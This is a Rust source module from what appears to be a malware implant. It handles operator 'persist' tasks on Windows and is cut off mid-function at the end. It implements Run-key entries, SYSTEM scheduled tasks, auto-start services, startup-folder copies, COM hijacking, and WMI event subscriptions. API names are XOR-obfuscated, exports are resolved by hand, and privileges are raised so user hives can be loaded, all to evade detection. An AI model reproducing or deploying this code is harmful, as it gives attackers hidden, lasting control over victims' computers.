//! Persistence — Phase 4.
//! Task type: "persist", args: {"method": "<name>", ...}

use crate::task::{Task, TaskOutput};

pub fn exec_persist(task: &Task) -> TaskOutput {
    #[cfg(target_os = "windows")]
    return exec_persist_win(task);
    #[cfg(not(target_os = "windows"))]
    TaskOutput::failure("persist: Windows only")
}

#[cfg(target_os = "windows")]
fn exec_persist_win(task: &Task) -> TaskOutput {
    let args = match task.args.as_deref() {
        Some(a) => a,
        None    => return TaskOutput::failure("persist: no args"),
    };
    let v: serde_json::Value = match serde_json::from_slice(args) {
        Ok(v)  => v,
        Err(e) => return TaskOutput::failure(&format!("persist: {e}")),
    };
    match v.get("method").and_then(|m| m.as_str()).unwrap_or("") {
        "reg"       => persist_reg(&v),
        "task"      => persist_task(&v),
        "svc"       => persist_svc(&v),
        "startup"   => persist_startup(&v),
        "com"       => persist_com(&v),
        "com-rm"    => persist_com_remove(&v),
        "wmi"       => persist_wmi(&v),
        "reg-rm"    => persist_reg_remove(&v),
        "svc-rm"    => persist_svc_remove(&v),
        other => TaskOutput::failure(&format!("persist: unknown method: {other}")),
    }
}

// ── Registry Run key (HKCU) ───────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn persist_reg(v: &serde_json::Value) -> TaskOutput {
    let name = match v.get("name").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/reg: missing name") };
    let path = match v.get("path").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/reg: missing path") };
    let hive  = v.get("hive").and_then(|s| s.as_str()).unwrap_or("hkcu");

    let subkey = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
    match reg_set(hive, subkey, name, path) {
        Ok(()) => TaskOutput::success(format!("persist/reg: set {hive}\\{subkey}\\{name}").into_bytes()),
        Err(e) => TaskOutput::failure(&format!("persist/reg: {e}")),
    }
}

#[cfg(target_os = "windows")]
fn persist_reg_remove(v: &serde_json::Value) -> TaskOutput {
    let name = match v.get("name").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/reg-rm: missing name") };
    let hive = v.get("hive").and_then(|s| s.as_str()).unwrap_or("hkcu");
    let subkey = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
    match reg_del_value(hive, subkey, name) {
        Ok(()) => TaskOutput::success(b"persist/reg: removed".to_vec()),
        Err(e) => TaskOutput::failure(&format!("persist/reg-rm: {e}")),
    }
}

// ── Scheduled task (via schtasks.exe) ────────────────────────────────────────

#[cfg(target_os = "windows")]
fn persist_task(v: &serde_json::Value) -> TaskOutput {
    let name    = match v.get("name").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/task: missing name") };
    let path    = match v.get("path").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/task: missing path") };
    let trigger = v.get("trigger").and_then(|s| s.as_str()).unwrap_or("ONLOGON");
    let user    = v.get("user").and_then(|s| s.as_str()).unwrap_or("SYSTEM");

    let cmd = format!(
        "schtasks /Create /TN \"{name}\" /TR \"{path}\" /SC {trigger} /RU \"{user}\" /F"
    );
    shell_run(&cmd)
        .map(|out| TaskOutput::success(out))
        .unwrap_or_else(|e| TaskOutput::failure(&e))
}

// ── Service persistence ───────────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn persist_svc(v: &serde_json::Value) -> TaskOutput {
    let name = match v.get("name").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/svc: missing name") };
    let disp = v.get("display").and_then(|s| s.as_str()).unwrap_or(name);
    let path = match v.get("path").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/svc: missing path") };

    let adv = adv_base();
    if adv == 0 { return TaskOutput::failure("persist/svc: advapi32 not found"); }

    type OpenSCMFn       = unsafe extern "system" fn(*const u8, *const u8, u32) -> isize;
    type CreateSvcAFn    = unsafe extern "system" fn(isize,*const u8,*const u8,u32,u32,u32,u32,*const u8,*const u8,*mut u32,*const u8,*const u8,*const u8) -> isize;
    type CloseHandleSvcFn = unsafe extern "system" fn(isize) -> i32;

    let p_open   = unsafe { adv_fn(adv, &[0x15,0x2A,0x3F,0x34,0x09,0x19,0x17,0x3B,0x34,0x3B,0x3D,0x3F,0x28,0x1B,0x5A]) };
    let p_create = unsafe { adv_fn(adv, &[0x19,0x28,0x3F,0x3B,0x2E,0x3F,0x09,0x3F,0x28,0x2C,0x33,0x39,0x3F,0x1B,0x5A]) };
    let p_close  = unsafe { adv_fn(adv, &[0x19,0x36,0x35,0x29,0x3F,0x09,0x3F,0x28,0x2C,0x33,0x39,0x3F,0x12,0x3B,0x34,0x3E,0x36,0x3F,0x5A]) };

    let (fn_open, fn_create, fn_close) = match (p_open, p_create, p_close) {
        (Some(a), Some(b), Some(c)) => (
            unsafe { core::mem::transmute::<_, OpenSCMFn>(a) },
            unsafe { core::mem::transmute::<_, CreateSvcAFn>(b) },
            unsafe { core::mem::transmute::<_, CloseHandleSvcFn>(c) },
        ),
        _ => return TaskOutput::failure("persist/svc: fn resolve failed"),
    };

    const SC_MANAGER_ALL_ACCESS: u32 = 0xF003F;
    const SERVICE_WIN32_OWN_PROCESS: u32 = 0x10;
    const SERVICE_AUTO_START: u32 = 0x02;
    const SERVICE_ERROR_NORMAL: u32 = 0x01;
    const SERVICE_ALL_ACCESS: u32 = 0xF01FF;

    let scm = unsafe { fn_open(core::ptr::null(), core::ptr::null(), SC_MANAGER_ALL_ACCESS) };
    if scm == 0 { return TaskOutput::failure("persist/svc: OpenSCManager failed"); }

    let svc_name = match std::ffi::CString::new(name) { Ok(c) => c, Err(_) => { unsafe { fn_close(scm) }; return TaskOutput::failure("persist/svc: bad name"); } };
    let svc_disp = match std::ffi::CString::new(disp) { Ok(c) => c, Err(_) => { unsafe { fn_close(scm) }; return TaskOutput::failure("persist/svc: bad disp"); } };
    let svc_path = match std::ffi::CString::new(path) { Ok(c) => c, Err(_) => { unsafe { fn_close(scm) }; return TaskOutput::failure("persist/svc: bad path"); } };

    let svc = unsafe { fn_create(
        scm,
        svc_name.as_ptr() as *const u8,
        svc_disp.as_ptr() as *const u8,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_NORMAL,
        svc_path.as_ptr() as *const u8,
        core::ptr::null(), core::ptr::null_mut(), core::ptr::null(), core::ptr::null(), core::ptr::null(),
    )};
    unsafe { fn_close(scm) };

    if svc == 0 {
        TaskOutput::failure("persist/svc: CreateService failed")
    } else {
        unsafe { fn_close(svc) };
        TaskOutput::success(format!("persist/svc: created service '{name}'").into_bytes())
    }
}

#[cfg(target_os = "windows")]
fn persist_svc_remove(v: &serde_json::Value) -> TaskOutput {
    let name = match v.get("name").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/svc-rm: missing name") };

    let adv = adv_base();
    if adv == 0 { return TaskOutput::failure("persist/svc-rm: advapi32 not found"); }

    type OpenSCMFn  = unsafe extern "system" fn(*const u8, *const u8, u32) -> isize;
    type OpenSvcFn  = unsafe extern "system" fn(isize, *const u8, u32) -> isize;
    type DeleteFn   = unsafe extern "system" fn(isize) -> i32;
    type CloseFn    = unsafe extern "system" fn(isize) -> i32;

    // OpenSCManagerA, OpenServiceA, DeleteService, CloseServiceHandle  (XOR 0x5A)
    let p_scm  = unsafe { adv_fn(adv, &[0x15,0x2A,0x3F,0x34,0x09,0x19,0x17,0x3B,0x34,0x3B,0x3D,0x3F,0x28,0x1B,0x5A]) };
    let p_open = unsafe { adv_fn(adv, &[0x15,0x2A,0x3F,0x34,0x09,0x3F,0x28,0x2C,0x33,0x39,0x3F,0x1B,0x5A]) };
    let p_del  = unsafe { adv_fn(adv, &[0x1E,0x3F,0x36,0x3F,0x2E,0x3F,0x09,0x3F,0x28,0x2C,0x33,0x39,0x3F,0x5A]) };
    let p_cls  = unsafe { adv_fn(adv, &[0x19,0x36,0x35,0x29,0x3F,0x09,0x3F,0x28,0x2C,0x33,0x39,0x3F,0x12,0x3B,0x34,0x3E,0x36,0x3F,0x5A]) };

    let (fn_scm, fn_open, fn_del, fn_cls) = match (p_scm, p_open, p_del, p_cls) {
        (Some(a), Some(b), Some(c), Some(d)) => (
            unsafe { core::mem::transmute::<_, OpenSCMFn>(a) },
            unsafe { core::mem::transmute::<_, OpenSvcFn>(b) },
            unsafe { core::mem::transmute::<_, DeleteFn>(c) },
            unsafe { core::mem::transmute::<_, CloseFn>(d) },
        ),
        _ => return TaskOutput::failure("persist/svc-rm: fn resolve failed"),
    };

    const SC_MANAGER_CONNECT: u32 = 0x0001;
    const DELETE: u32 = 0x00010000;

    let scm = unsafe { fn_scm(core::ptr::null(), core::ptr::null(), SC_MANAGER_CONNECT) };
    if scm == 0 { return TaskOutput::failure("persist/svc-rm: OpenSCManager failed"); }

    let svc_name = match std::ffi::CString::new(name) {
        Ok(c) => c,
        Err(_) => { unsafe { fn_cls(scm) }; return TaskOutput::failure("persist/svc-rm: bad name"); }
    };

    let svc = unsafe { fn_open(scm, svc_name.as_ptr() as *const u8, DELETE) };
    if svc == 0 {
        unsafe { fn_cls(scm) };
        return TaskOutput::failure(&format!("persist/svc-rm: OpenService failed for '{name}'"));
    }

    let ok = unsafe { fn_del(svc) };
    unsafe { fn_cls(svc) };
    unsafe { fn_cls(scm) };

    if ok != 0 {
        TaskOutput::success(format!("persist/svc-rm: deleted service '{name}'").into_bytes())
    } else {
        TaskOutput::failure(&format!("persist/svc-rm: DeleteService failed for '{name}'"))
    }
}

// ── Startup folder persistence ────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn persist_startup(v: &serde_json::Value) -> TaskOutput {
    let src  = match v.get("src").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/startup: missing src") };
    let name = match v.get("name").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/startup: missing name") };

    let startup_dir = if let Ok(ap) = std::env::var("APPDATA") {
        format!("{ap}\\Microsoft\\Windows\\Start Menu\\Programs\\Startup")
    } else if let Ok(up) = std::env::var("USERPROFILE") {
        format!("{up}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup")
    } else {
        "C:\\Users\\Administrator\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup".to_string()
    };
    let dest = format!("{startup_dir}\\{name}");
    let _ = std::fs::create_dir_all(&startup_dir);

    match std::fs::copy(src, &dest) {
        Ok(_)  => TaskOutput::success(format!("persist/startup: copied to {dest}").into_bytes()),
        Err(e) => TaskOutput::failure(&format!("persist/startup: {e}")),
    }
}

// ── COM hijack (HKCU InprocServer32) ─────────────────────────────────────────
//
// Writes a DLL path under HKCU\Software\Classes\CLSID\{clsid}\InprocServer32
// so that when any process activates the COM class, our DLL is loaded instead.

#[cfg(target_os = "windows")]
fn persist_com(v: &serde_json::Value) -> TaskOutput {
    let clsid   = match v.get("clsid").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/com: missing clsid") };
    let dll_path = match v.get("dll").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/com: missing dll") };

    let subkey = format!("Software\\Classes\\CLSID\\{clsid}\\InprocServer32");
    match reg_set("hkcu", &subkey, "", dll_path) {
        Ok(()) => {}
        Err(e) => return TaskOutput::failure(&format!("persist/com: {e}")),
    }
    match reg_set("hkcu", &subkey, "ThreadingModel", "Apartment") {
        Ok(()) => {}
        Err(e) => return TaskOutput::failure(&format!("persist/com: ThreadingModel: {e}")),
    }
    TaskOutput::success(format!("persist/com: hijacked CLSID {clsid}").into_bytes())
}

#[cfg(target_os = "windows")]
fn persist_com_remove(v: &serde_json::Value) -> TaskOutput {
    let clsid = match v.get("clsid").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/com-rm: missing clsid") };
    let cmd = format!("reg delete \"HKCU\\Software\\Classes\\CLSID\\{}\" /f", clsid);
    shell_run(&cmd)
        .map(|_| TaskOutput::success(format!("persist/com-rm: removed CLSID {clsid}").into_bytes()))
        .unwrap_or_else(|e| TaskOutput::failure(&format!("persist/com-rm: {e}")))
}

// ── WMI subscription (via mofcomp.exe — no cmd.exe, no PowerShell) ──────────

#[cfg(target_os = "windows")]
fn persist_wmi(v: &serde_json::Value) -> TaskOutput {
    let name = match v.get("name").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/wmi: missing name") };
    let cmd  = match v.get("cmd").and_then(|s| s.as_str()) { Some(s) => s, None => return TaskOutput::failure("persist/wmi: missing cmd") };

    let cmd_mof = cmd.replace('\\', "\\\\").replace('"', "\\\"");

    let mof = format!(
        "#pragma namespace (\"\\\\\\\\.\\\\root\\\\subscription\")\r\n\
         instance of __EventFilter as $filter {{\r\n\
             Name = \"{name}\";\r\n\
             EventNameSpace = \"root\\\\cimv2\";\r\n\
             QueryLanguage = \"WQL\";\r\n\
             Query = \"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime>=120 AND TargetInstance.SystemUpTime<180\";\r\n\
         }};\r\n\
         instance of CommandLineEventConsumer as $consumer {{\r\n\
             Name = \"{name}\";\r\n\
             CommandLineTemplate = \"{cmd_mof}\";\r\n\
         }};\r\n\
         instance of __FilterToConsumerBinding {{\r\n\
             Filter = $filter;\r\n\
             Consumer = $consumer;\r\n\
         }};\r\n"
    );

    let windir = std::env::var("WINDIR").unwrap_or_else(|_| "C:\\Windows".into());
    let mof_path = std::env::temp_dir().join(format!("dm_{name}.mof"));
    if let Err(e) = std::fs::write(&mof_path, mof.as_bytes()) {
        return TaskOutput::failure(&format!("persist/wmi: write mof: {e}"));
    }

    use std::os::windows::process::CommandExt;
    const CREATE_NO_WINDOW: u32 = 0x08000000;
    let result = std::process::Command::new(format!("{windir}\\System32\\wbem\\mofcomp.exe"))
        .arg(mof_path.to_str().unwrap_or(""))
        .creation_flags(CREATE_NO_WINDOW)
        .output();
    let _ = std::fs::remove_file(&mof_path);

    match result {
        Ok(o) if o.status.success() => TaskOutput::success(format!("persist/wmi: subscription '{name}' created").into_bytes()),
        Ok(o)  => {
            let err = String::from_utf8_lossy(&[o.stdout, o.stderr].concat()).to_string();
            TaskOutput::failure(&format!("persist/wmi: mofcomp failed: {err}"))
        }
        Err(e) => TaskOutput::failure(&format!("persist/wmi: spawn: {e}")),
    }
}

// ── Registry helpers ──────────────────────────────────────────────────────────

#[cfg(target_os = "windows")]
fn adv_base() -> usize {
    crate::loader::get_module_base(
        crate::obfs::dec(&[0x3B,0x3E,0x2C,0x3B,0x2A,0x33,0x69,0x68,0x74,0x3E,0x36,0x36,0x5A]).as_ptr()
    )
}

#[cfg(target_os = "windows")]
unsafe fn adv_fn(base: usize, enc: &[u8]) -> Option<*const u8> {
    crate::loader::get_export_by_name(base, crate::obfs::dec(enc).as_ptr())
}

// Returns (handle, needs_close). Opens the calling process user's hive by
// reading the SID from the process token and using HKEY_USERS\<SID> directly.
#[cfg(target_os = "windows")]
fn reg_root(hive: &str) -> (isize, bool) {
    const HKCU_CONST: isize = -2147483647isize;
    const HKLM: isize = -2147483646isize;
    const KEY_WRITE: u32 = 0x20006;
    if hive.eq_ignore_ascii_case("hklm") { return (HKLM, false); }
    // "RegOpenCurrentUser\0" XOR 0x5A — works in service/network-logon contexts
    const ROCU_ENC: [u8; 19] = [0x08,0x3F,0x3D,0x15,0x2A,0x3F,0x34,0x19,0x2F,0x28,0x28,0x3F,0x34,0x2E,0x0F,0x29,0x3F,0x28,0x5A];
    let adv = adv_base();
    if adv != 0 {
        if let Some(p) = unsafe { adv_fn(adv, &ROCU_ENC) } {
            type RegOpenCurrentUserFn = unsafe extern "system" fn(u32, *mut isize) -> i32;
            let fn_rocu: RegOpenCurrentUserFn = unsafe { core::mem::transmute(p) };
            let mut hkey: isize = 0;
            if unsafe { fn_rocu(KEY_WRITE, &mut hkey) } == 0 { return (hkey, true); }
            if unsafe { fn_rocu(0x6, &mut hkey) } == 0 { return (hkey, true); }
        }
    }
    open_hive_for_token_user(KEY_WRITE).map(|h| (h, true)).unwrap_or((HKCU_CONST, false))
}

#[cfg(target_os = "windows")]
fn open_hive_for_token_user(access: u32) -> Option<isize> {
    // "NtQueryInformationToken\0" XOR 0x5A
    const NTQIT_ENC: [u8; 24] = [0x14,0x2E,0x0B,0x2F,0x3F,0x28,0x23,0x13,0x34,0x3C,0x35,0x28,0x37,0x3B,0x2E,0x33,0x35,0x34,0x0E,0x35,0x31,0x3F,0x34,0x5A];
    // "ntdll.dll\0" XOR 0x5A
    const NTDLL_ENC: [u8; 10] = [0x34,0x2E,0x3E,0x36,0x36,0x74,0x3E,0x36,0x36,0x5A];
    // "RegOpenKeyExA\0" XOR 0x5A
    const ROKE_ENC: [u8; 14] = [0x08,0x3F,0x3D,0x15,0x2A,0x3F,0x34,0x11,0x3F,0x23,0x1F,0x22,0x1B,0x5A];
    type NtQueryInfoTokenFn = unsafe extern "system" fn(isize, u32, *mut u8, u32, *mut u32) -> i32;
    type RegOpenKeyExAFn    = unsafe extern "system" fn(isize, *const u8, u32, u32, *mut isize) -> i32;
    let ntdll = crate::loader::get_module_base(crate::obfs::dec(&NTDLL_ENC).as_ptr());
    let adv = adv_base();
    if ntdll == 0 || adv == 0 { return None; }
    let p_nqit = unsafe { crate::loader::get_export_by_name(ntdll, crate::obfs::dec(&NTQIT_ENC).as_ptr()) }?;
    let p_roke = unsafe { adv_fn(adv, &ROKE_ENC) }?;
    let fn_nqit: NtQueryInfoTokenFn = unsafe { core::mem::transmute(p_nqit) };
    let fn_roke: RegOpenKeyExAFn    = unsafe { core::mem::transmute(p_roke) };
    const TOKEN_USER_CLASS: u32 = 1;
    const CURRENT_PROC_TOKEN: isize = -4;
    let mut buf = [0u8; 256];
    let mut needed: u32 = 0;
    if unsafe { fn_nqit(CURRENT_PROC_TOKEN, TOKEN_USER_CLASS, buf.as_mut_ptr(), buf.len() as u32, &mut needed) } != 0 {
        return None;
    }
    let sid_ptr: *const u8 = unsafe { *(buf.as_ptr() as *const *const u8) };
    if sid_ptr.is_null() { return None; }
    let sid_str = sid_to_string_inline(sid_ptr)?;
    const HKEY_USERS: isize = -2147483645isize;
    let subkey_c = std::ffi::CString::new(sid_str.clone()).ok()?;
    let mut hkey: isize = 0;
    let r = unsafe { fn_roke(HKEY_USERS, subkey_c.as_ptr() as *const u8, 0, access, &mut hkey) };
    if r == 0 { return Some(hkey); }
    // Retry with minimal rights — READ_CONTROL may be denied for session-loaded hives
    const MINIMAL: u32 = 0x6; // KEY_SET_VALUE | KEY_CREATE_SUB_KEY
    if access != MINIMAL {
        let mut hkey_min: isize = 0;
        let r_min = unsafe { fn_roke(HKEY_USERS, subkey_c.as_ptr() as *const u8, 0, MINIMAL, &mut hkey_min) };
        if r_min == 0 { return Some(hkey_min); }
    }
    // Hive not loaded — try to load it from disk (common in network-logon contexts)
    if hive_load_for_sid(&sid_str, adv) {
        let mut hkey2: isize = 0;
        let r2 = unsafe { fn_roke(HKEY_USERS, subkey_c.as_ptr() as *const u8, 0, MINIMAL, &mut hkey2) };
        if r2 == 0 { return Some(hkey2); }
    }
    None
}

// Loads the user hive from disk under HKEY_USERS\<sid>.
// Returns true if the hive is now loaded (either was already, or we loaded it).
#[cfg(target_os = "windows")]
fn hive_load_for_sid(sid_str: &str, adv: usize) -> bool {
    // "RegQueryValueExA\0" XOR 0x5A
    const RQVE_ENC: [u8; 17] = [0x08,0x3F,0x3D,0x0B,0x2F,0x3F,0x28,0x23,0x0C,0x3B,0x36,0x2F,0x3F,0x1F,0x22,0x1B,0x5A];
    // "RegLoadKeyA\0" XOR 0x5A
    const RLK_ENC:  [u8; 12] = [0x08,0x3F,0x3D,0x16,0x35,0x3B,0x3E,0x11,0x3F,0x23,0x1B,0x5A];
    // "RegOpenKeyExA\0" for HKLM read
    const ROKE_ENC: [u8; 14] = [0x08,0x3F,0x3D,0x15,0x2A,0x3F,0x34,0x11,0x3F,0x23,0x1F,0x22,0x1B,0x5A];
    // "RegCloseKey\0" XOR 0x5A
    const RCK_ENC:  [u8; 12] = [0x08,0x3F,0x3D,0x19,0x36,0x35,0x29,0x3F,0x11,0x3F,0x23,0x5A];
    // "NtAdjustPrivilegesToken\0" XOR 0x5A - enables SE_RESTORE_PRIVILEGE
    const NAPT_ENC: [u8; 24] = [0x14,0x2E,0x1B,0x3E,0x30,0x2F,0x29,0x2E,0x0A,0x28,0x33,0x2C,0x33,0x36,0x3F,0x3D,0x3F,0x29,0x0E,0x35,0x31,0x3F,0x34,0x5A];

    type RegOpenKeyExAFn   = unsafe extern "system" fn(isize, *const u8, u32, u32, *mut isize) -> i32;
    type RegQueryValueExAFn = unsafe extern "system" fn(isize, *const u8, *mut u32, *mut u32, *mut u8, *mut u32) -> i32;
    type RegCloseKeyFn     = unsafe extern "system" fn(isize) -> i32;
    type RegLoadKeyAFn     = unsafe extern "system" fn(isize, *const u8, *const u8) -> i32;
    type NtAdjPrivFn       = unsafe extern "system" fn(isize, u8, *const u32, u32, *mut u32, *mut u32) -> i32;

    let ntdll = crate::loader::get_module_base(crate::obfs::dec(&[0x34,0x2E,0x3E,0x36,0x36,0x74,0x3E,0x36,0x36,0x5A]).as_ptr());
    let p_roke = unsafe { adv_fn(adv, &ROKE_ENC) };
    let p_rqve = unsafe { adv_fn(adv, &RQVE_ENC) };
    let p_rlk  = unsafe { adv_fn(adv, &RLK_ENC) };
    let p_rck  = unsafe { adv_fn(adv, &RCK_ENC) };
    let p_napt = if ntdll != 0 {
        unsafe { crate::loader::get_export_by_name(ntdll, crate::obfs::dec(&NAPT_ENC).as_ptr()) }
    } else { None };

    let (fn_roke, fn_rqve, fn_rlk, fn_rck) = match (p_roke, p_rqve, p_rlk, p_rck) {
        (Some(a), Some(b), Some(c), Some(d)) => (
            unsafe { core::mem::transmute::<_, RegOpenKeyExAFn>(a) },
            unsafe { core::mem::transmute::<_, RegQueryValueExAFn>(b) },
            unsafe { core::mem::transmute::<_, RegLoadKeyAFn>(c) },
            unsafe { core::mem::transmute::<_, RegCloseKeyFn>(d) },
        ),
        _ => return false,
    };

    // Enable SE_RESTORE_PRIVILEGE (LUID={18,0}) + SE_BACKUP_PRIVILEGE (LUID={17,0})
    if let Some(p) = p_napt {
        let fn_napt: NtAdjPrivFn = unsafe { core::mem::transmute(p) };
        // TOKEN_PRIVILEGES: count=2, then [LUID.Low, LUID.High, Attrs] × 2
        // SE_PRIVILEGE_ENABLED = 2
        let tp: [u32; 7] = [2, 17, 0, 2, 18, 0, 2];
        unsafe { fn_napt(-4isize, 0u8, tp.as_ptr(), 28u32, core::ptr::null_mut(), core::ptr::null_mut()); }
    }

    // Read ProfileImagePath from HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\<SID>
    const HKLM: isize = -2147483646isize;
    const KEY_READ: u32 = 0x20019;
    let profile_list_key = format!("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\ProfileList\\{}", sid_str);
    let pl_key_c = match std::ffi::CString::new(profile_list_key) { Ok(c) => c, Err(_) => return false };
    let pip_val_c = match std::ffi::CString::new("ProfileImagePath") { Ok(c) => c, Err(_) => return false };
    let mut hpl: isize = 0;
    if unsafe { fn_roke(HKLM, pl_key_c.as_ptr() as *const u8, 0, KEY_READ, &mut hpl) } != 0 {
        return false;
    }
    let mut path_buf = [0u8; 512];
    let mut cb: u32 = path_buf.len() as u32;
    let mut vtype: u32 = 0;
    let qr = unsafe { fn_rqve(hpl, pip_val_c.as_ptr() as *const u8, core::ptr::null_mut(), &mut vtype, path_buf.as_mut_ptr(), &mut cb) };
    unsafe { fn_rck(hpl) };
    if qr != 0 || cb < 2 { return false; }
    let path_bytes = &path_buf[..cb as usize];
    let path_len = path_bytes.iter().position(|&b| b == 0).unwrap_or(path_bytes.len());
    let profile_path = match std::str::from_utf8(&path_bytes[..path_len]) { Ok(s) => s, Err(_) => return false };

    let hive_file = format!("{}\\NTUSER.DAT", profile_path);
    let hive_file_c = match std::ffi::CString::new(hive_file) { Ok(c) => c, Err(_) => return false };
    let sid_c = match std::ffi::CString::new(sid_str) { Ok(c) => c, Err(_) => return false };
    const HKEY_USERS: isize = -2147483645isize;
    let lr = unsafe { fn_rlk(HKEY_USERS, sid_c.as_ptr() as *const u8, hive_file_c.as_ptr() as *const u8) };
    // 0=success, 32=ERROR_SHARING_VIOLATION (hive already loaded), 183=ERROR_ALREADY_EXISTS
    lr == 0 || lr == 32 || lr == 183
}

#[cfg(target_os = "windows")]
fn sid_to_string_inline(sid: *const u8) -> Option<String> {
    unsafe {
        let rev       = *sid as u32;
        let sub_count = *sid.add(1) as usize;
        if rev != 1 || sub_count > 15 { return None; }
        let auth: u64 = ((*sid.add(2) as u64) << 40) | ((*sid.add(3) as u64) << 32)
                      | ((*sid.add(4) as u64) << 24) | ((*sid.add(5) as u64) << 16)
                      | ((*sid.add(6) as u64) <<  8) |  (*sid.add(7) as u64);
        let mut s = std::format!("S-{}-{}", rev, auth);
        let sub = sid.add(8) as *const u32;
        for i in 0..sub_count { s.push('-'); s.push_str(&(*sub.add(i)).to_string()); }
        Some(s)
    }
}

#[cfg(target_os = "windows")]
fn reg_close_root(h: isize, owned: bool) {
    if !owned { return; }
    type RegCloseKeyFn = unsafe extern "system" fn(isize) -> i32;
    let adv = adv_base();
    if adv == 0 { return; }
    if let Some(p) = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x19,0x36,0x35,0x29,0x3F,0x11,0x3F,0x23,0x5A]) } {
        let f: RegCloseKeyFn = unsafe { core::mem::transmute(p) };
        unsafe { f(h) };
    }
}

#[cfg(target_os = "windows")]
fn reg_set(hive: &str, subkey: &str, value_name: &str, data: &str) -> Result<(), String> {
    const KEY_WRITE: u32 = 0x20006;
    const REG_SZ: u32 = 1;

    type RegCreateKeyExAFn = unsafe extern "system" fn(isize,*const u8,u32,*const u8,u32,u32,*const u8,*mut isize,*mut u32) -> i32;
    type RegSetValueExAFn  = unsafe extern "system" fn(isize,*const u8,u32,u32,*const u8,u32) -> i32;
    type RegCloseKeyFn     = unsafe extern "system" fn(isize) -> i32;

    let adv = adv_base();
    if adv == 0 { return Err("advapi32 not found".into()); }
    let p_c = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x19,0x28,0x3F,0x3B,0x2E,0x3F,0x11,0x3F,0x23,0x1F,0x22,0x1B,0x5A]) };
    let p_s = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x09,0x3F,0x2E,0x0C,0x3B,0x36,0x2F,0x3F,0x1F,0x22,0x1B,0x5A]) };
    let p_x = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x19,0x36,0x35,0x29,0x3F,0x11,0x3F,0x23,0x5A]) };
    let (fc, fs, fx) = match (p_c, p_s, p_x) {
        (Some(a), Some(b), Some(c)) => (
            unsafe { core::mem::transmute::<_, RegCreateKeyExAFn>(a) },
            unsafe { core::mem::transmute::<_, RegSetValueExAFn>(b) },
            unsafe { core::mem::transmute::<_, RegCloseKeyFn>(c) },
        ),
        _ => return Err("fn resolve failed".into()),
    };

    let (root, root_owned) = reg_root(hive);
    let sub  = std::ffi::CString::new(subkey).map_err(|e| e.to_string())?;
    let vn   = std::ffi::CString::new(value_name).map_err(|e| e.to_string())?;
    let dat  = std::ffi::CString::new(data).map_err(|e| e.to_string())?;
    let bytes = dat.as_bytes_with_nul();

    let mut hkey: isize = 0;
    let mut disp: u32 = 0;
    let r = unsafe { fc(root, sub.as_ptr() as *const u8, 0, core::ptr::null(), 0, KEY_WRITE, core::ptr::null(), &mut hkey, &mut disp) };
    if r != 0 {
        reg_close_root(root, root_owned);
        return Err(format!("RegCreateKeyEx: {r}"));
    }

    unsafe { fs(hkey, vn.as_ptr() as *const u8, 0, REG_SZ, bytes.as_ptr(), bytes.len() as u32) };
    unsafe { fx(hkey) };
    reg_close_root(root, root_owned);
    Ok(())
}

#[cfg(target_os = "windows")]
fn reg_del_value(hive: &str, subkey: &str, value_name: &str) -> Result<(), String> {
    const KEY_WRITE: u32 = 0x20006;

    type RegOpenKeyExAFn   = unsafe extern "system" fn(isize,*const u8,u32,u32,*mut isize) -> i32;
    type RegDeleteValueAFn = unsafe extern "system" fn(isize,*const u8) -> i32;
    type RegCloseKeyFn     = unsafe extern "system" fn(isize) -> i32;

    let adv = adv_base();
    if adv == 0 { return Err("advapi32 not found".into()); }
    let p_o = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x15,0x2A,0x3F,0x34,0x11,0x3F,0x23,0x1F,0x22,0x1B,0x5A]) };
    let p_d = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x1E,0x3F,0x36,0x3F,0x2E,0x3F,0x0C,0x3B,0x36,0x2F,0x3F,0x1B,0x5A]) };
    let p_x = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x19,0x36,0x35,0x29,0x3F,0x11,0x3F,0x23,0x5A]) };
    let (fo, fd, fx) = match (p_o, p_d, p_x) {
        (Some(a), Some(b), Some(c)) => (
            unsafe { core::mem::transmute::<_, RegOpenKeyExAFn>(a) },
            unsafe { core::mem::transmute::<_, RegDeleteValueAFn>(b) },
            unsafe { core::mem::transmute::<_, RegCloseKeyFn>(c) },
        ),
        _ => return Err("fn resolve failed".into()),
    };

    let (root, root_owned) = reg_root(hive);
    let sub = std::ffi::CString::new(subkey).map_err(|e| e.to_string())?;
    let vn  = std::ffi::CString::new(value_name).map_err(|e| e.to_string())?;
    let mut hkey: isize = 0;
